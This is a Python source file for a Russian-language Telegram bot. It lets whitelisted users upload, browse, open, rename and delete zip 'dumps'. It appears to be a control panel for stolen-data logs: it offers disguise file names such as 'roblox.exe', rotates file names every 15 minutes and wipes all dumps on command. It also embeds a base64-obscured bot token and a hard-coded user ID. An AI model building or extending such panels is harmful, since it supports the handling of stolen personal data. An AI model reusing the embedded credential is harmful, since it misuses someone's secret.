# language: Python 3.11+, file: bot.py
import os, json, base64, zipfile, time, threading, random, string
from pathlib import Path
import urllib.request, urllib.parse

TG_TOKEN = base64.b64decode("OTE2OTQ4NzE0NDpBQUdTVDktSEV2Q2lJeHZ4aTVhY05QeW5RUGo2UmxFUmtVMA==").decode()
ALLOWED_IDS = {1874195129}
DUMP_DIR = Path("dumps"); DUMP_DIR.mkdir(exist_ok=True)

STATE = {
    "timer_on": False,
    "custom_name": None,
    "mode": "main",
    "last_dump": None,
}

def api(method, data=None, timeout=20):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/{method}"
    req = urllib.request.Request(url, data=data) if data is not None else urllib.request.Request(url)
    try:
        return json.loads(urllib.request.urlopen(req, timeout=timeout).read().decode())
    except Exception as e:
        return {"ok": False, "error": str(e)}

def send(chat_id, text, kb=None):
    data = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if kb:
        data["reply_markup"] = json.dumps(kb)
    api("sendMessage", urllib.parse.urlencode(data).encode())

def answer_cb(cb_id, text):
    api("answerCallbackQuery", urllib.parse.urlencode({"callback_query_id": cb_id, "text": text}).encode())

def download_file(file_id, dst):
    r = api("getFile", urllib.parse.urlencode({"file_id": file_id}).encode())
    if not r.get("ok"):
        return False
    urllib.request.urlretrieve(
        f"https://api.telegram.org/file/bot{TG_TOKEN}/{r['result']['file_path']}", dst)
    return True

def main_menu():
    return {"inline_keyboard": [
        [{"text": "📦 Дампы", "callback_data": "dumps"}],
        [{"text": "📊 Стата", "callback_data": "stats"}],
        [{"text": "✏️ Имя файла", "callback_data": "rename"}],
        [{"text": "⏱ Таймер 15м", "callback_data": "timer"}],
        [{"text": "👥 Доступ", "callback_data": "access"}],
        [{"text": "🧹 Очистить", "callback_data": "clear"}],
    ]}

def dumps_menu(files):
    rows = [[{"text": f"🗂 {f.name} ({f.stat().st_size // 1024} КБ)",
              "callback_data": f"open:{f.name}"}] for f in files[:10]]
    rows.append([{"text": "⬅️ Назад", "callback_data": "back"}])
    return {"inline_keyboard": rows}

def parts_menu(names):
    rows = [[{"text": f"📄 {fn}", "callback_data": f"part:{fn}"}] for fn in names]
    rows.append([{"text": "⬅️ Назад", "callback_data": "dumps"}])
    return {"inline_keyboard": rows}

def _rand_name():
    return "".join(random.choices(string.ascii_letters + string.digits, k=8)) + ".zip"

def start_timer():
    if STATE["timer_on"]:
        return
    def loop():
        while STATE["timer_on"]:
            STATE["custom_name"] = _rand_name()
            time.sleep(900)
    STATE["timer_on"] = True
    threading.Thread(target=loop, daemon=True).start()

def stop_timer():
    STATE["timer_on"] = False

def handle_update(upd):
    if "callback_query" in upd:
        cb = upd["callback_query"]
        cid = cb["from"]["id"]
        if cid not in ALLOWED_IDS:
            answer_cb(cb["id"], "⛔")
            return
        data = cb["data"]
        chat_id = cb["message"]["chat"]["id"]
        msg_id = cb["message"]["message_id"]

        if data == "dumps":
            files = sorted(DUMP_DIR.glob("*.zip"), key=lambda p: p.stat().st_mtime, reverse=True)
            if not files:
                answer_cb(cb["id"], "Пусто")
                return
            answer_cb(cb["id"], "Список")
            api("editMessageText", urllib.parse.urlencode({
                "chat_id": chat_id, "message_id": msg_id, "text": "📦 <b>Дампы</b>",
                "parse_mode": "HTML", "reply_markup": json.dumps(dumps_menu(files))}).encode())

        elif data.startswith("open:"):
            fn = data.split(":", 1)[1]
            fp = DUMP_DIR / fn
            if not fp.exists():
                answer_cb(cb["id"], "Нет")
                return
            try:
                names = zipfile.ZipFile(fp).namelist()
            except Exception:
                names = []
            STATE["last_dump"] = str(fp)
            answer_cb(cb["id"], "Части")
            api("editMessageText", urllib.parse.urlencode({
                "chat_id": chat_id, "message_id": msg_id,
                "text": f"🗂 <b>{fn}</b>\nЧасти:", "parse_mode": "HTML",
                "reply_markup": json.dumps(parts_menu(names))}).encode())

        elif data.startswith("part:"):
            fn = data.split(":", 1)[1]
            fp = Path(STATE["last_dump"]) if STATE["last_dump"] else None
            if not fp or not fp.exists():
                answer_cb(cb["id"], "Нет дампа")
                return
            try:
                data_b = zipfile.ZipFile(fp).read(fn)
            except Exception:
                answer_cb(cb["id"], "Нет части")
                return
            answer_cb(cb["id"], "Шлю")
            text = data_b.decode("utf-8", "ignore")
            if len(text) <= 3900:
                send(chat_id, f"📄 <b>{fn}</b>\n<pre>{text[:3900]}</pre>")
            else:
                bnd = "----partbnd"
                body = (f"--{bnd}\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n{chat_id}\r\n"
                        f"--{bnd}\r\nContent-Disposition: form-data; name=\"document\"; filename=\"{fn}\"\r\n"
                        f"Content-Type: text/plain\r\n\r\n").encode() + data_b + f"\r\n--{bnd}--\r\n".encode()
                api("sendDocument", body, timeout=60)

        elif data == "stats":
            files = list(DUMP_DIR.glob("*.zip"))
            total = sum(f.stat().st_size for f in files)
            answer_cb(cb["id"], "Стата")
            send(chat_id, f"📊 Дампов: {len(files)}, размер: {total / 1024 / 1024:.2f} МБ")

        elif data == "rename":
            STATE["mode"] = "rename"
            answer_cb(cb["id"], "Введи имя")
            send(chat_id, "✏️ Напиши имя файла (например photo или roblox.exe):")

        elif data == "timer":
            if STATE["timer_on"]:
                stop_timer()
                answer_cb(cb["id"], "Таймер выкл")
                send(chat_id, "⏹ Таймер остановлен")
            else:
                start_timer()
                answer_cb(cb["id"], "Таймер вкл")
                send(chat_id, "⏱ Имя меняется каждые 15 минут")

        elif data == "access":
            answer_cb(cb["id"], "Доступ")
            send(chat_id, f"👥 Разрешённые ID: {', '.join(map(str, ALLOWED_IDS))}",
                 {"inline_keyboard": [
                     [{"text": "➕ Добавить ID", "callback_data": "add_id"}],
                     [{"text": "➖ Удалить ID", "callback_data": "del_id"}],
                     [{"text": "⬅️ Назад", "callback_data": "back"}],
                 ]})

        elif data == "add_id":
            STATE["mode"] = "add_id"
            answer_cb(cb["id"], "Введи ID")
            send(chat_id, "➕ Напиши ID друга:")

        elif data == "del_id":
            STATE["mode"] = "del_id"
            answer_cb(cb["id"], "Введи ID")
            send(chat_id, "➖ Напиши ID для удаления:")

        elif data == "clear":
            for f in DUMP_DIR.glob("*.zip"):
                try:
                    f.unlink()
                except Exception:
                    pass
            answer_cb(cb["id"], "Очищено")
            send(chat_id, "🧹 Дампы удалены")

        elif data == "back":
            answer_cb(cb["id"], "Назад")
            api("editMessageText", urllib.parse.urlencode({
                "chat_id": chat_id, "message_id": msg_id, "text": "Главное меню",
                "reply_markup": json.dumps(main_menu())}).encode())
        return

    if "message" in upd:
        msg = upd["message"]
        cid = msg["from"]["id"]
        chat_id = msg["chat"]["id"]
        if cid not in ALLOWED_IDS:
            send(chat_id, "⛔ Доступ запрещён")
            return

        if "document" in msg:
            doc = msg["document"]
            fn = STATE["custom_name"] or doc.get("file_name", "dump.zip")
            if not fn.endswith(".zip"):
                fn += ".zip"
            dst = DUMP_DIR / fn
            if download_file(doc["file_id"], dst):
                send(chat_id, f"✅ Дамп сохранён: {fn}", main_menu())
            return

        text = (msg.get("text") or "").strip()

        if STATE["mode"] == "rename":
            STATE["custom_name"] = text if text.endswith(".zip") else text + ".zip"
            STATE["mode"] = "main"
            send(chat_id, f"✏️ Имя установлено: {STATE['custom_name']}")
            return

        if STATE["mode"] == "add_id" and text.isdigit():
            ALLOWED_IDS.add(int(text))
            STATE["mode"] = "main"
            send(chat_id, f"👥 Добавлен ID: {text}")
            return

        if STATE["mode"] == "del_id" and text.isdigit():
            ALLOWED_IDS.discard(int(text))
            STATE["mode"] = "main"
            send(chat_id, f"➖ Удалён ID: {text}")
            return

        if text.startswith("/start"):
            send(chat_id, "👋 <b>Панель</b>", main_menu())
        elif text.startswith("/dumps"):
            files = sorted(DUMP_DIR.glob("*.zip"), key=lambda p: p.stat().st_mtime, reverse=True)
            send(chat_id, f"📦 Дампов: {len(files)}", dumps_menu(files) if files else main_menu())
        elif text.startswith("/stats"):
            files = list(DUMP_DIR.glob("*.zip"))
            total = sum(f.stat().st_size for f in files)
            send(chat_id, f"📊 Дампов: {len(files)}, размер: {total / 1024 / 1024:.2f} МБ", main_menu())
        else:
            send(chat_id, "Неизвестная команда. /start", main_menu())

def run():
    offset = 0
    while True:
        r = api("getUpdates", urllib.parse.urlencode({"offset": offset, "timeout": 25}).encode(), timeout=30)
        if r.get("ok"):
            for upd in r.get("result", []):
                offset = upd["update_id"] + 1
                try:
                    handle_update(upd)
                except Exception as e:
                    print("err:", e)
        time.sleep(1)

if __name__ == "__main__":
    print("Bot started. Allowed:", ALLOWED_IDS)
    run()